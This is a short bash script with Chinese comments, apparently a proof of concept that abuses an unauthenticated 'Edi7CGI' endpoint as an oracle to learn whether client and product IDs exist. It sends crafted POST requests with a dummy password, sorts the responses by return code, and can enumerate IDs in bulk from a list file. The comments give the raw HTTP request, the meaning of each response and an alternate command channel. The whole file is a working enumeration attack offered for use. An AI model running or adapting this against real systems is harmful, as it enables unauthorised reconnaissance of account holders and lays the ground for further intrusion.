#!/usr/bin/env bash
# Edi7CGI Comando=5/50 未授权 (Cliente, Produto) 存在性 oracle
# 用法: ./edi7_oracle.sh <HOST>                      # 单点验证
#       ./edi7_oracle.sh <HOST> client_list.txt      # 批量枚举
set -u
HOST="${1:?usage: $0 <HOST> [client_list]}"
URL="https://${HOST}/cgi-bin/Edi7CGI"
REF="https://${HOST}/index_login.htm"

probe() {
  curl -sS --noproxy '*' -m 20 \
    -H 'Content-Encoding: binary' \
    -H "Referer: ${REF}" \
    -H 'Content-Type: text/plain' \
    --data-raw "&Versao=3.0&Comando=5&ModoAcesso=W&Cliente=$1&Produto=$2&Senha=x&TipoAp=P" \
    "${URL}"
}

echo "[*] 正控 TESTE00/001:"; probe TESTE00 001; echo
echo "[*] 负控 0000001/001:"; probe 0000001 001; echo

if [ $# -ge 2 ] && [ -f "$2" ]; then
  while read -r c; do
    [ -z "$c" ] && continue
    r=$(probe "$c" 001)
    case "$r" in
      *"Code=0"*)     echo "HIT  $c  -> $r" ;;
      *"Code=2603"*)  : ;;
      *)              echo "ODD  $c  -> $r" ;;
    esac
    sleep 1
  done < "$2"
fi

# ---- raw HTTP ----
# POST /cgi-bin/Edi7CGI HTTP/1.1
# Host: edi7.<DOMAIN>
# Content-Encoding: binary
# Referer: https://edi7.<DOMAIN>/index_login.htm
# Content-Type: text/plain
#
# &Versao=3.0&Comando=5&ModoAcesso=W&Cliente=<ID>&Produto=<P>&Senha=x&TipoAp=P
#
# |Status=Ok|Code=0                          -> 存在
# |Status=Cliente não encontrado.|Code=2603   -> 不存在
# Comando=50 与 5 行为等价，可作备选通道。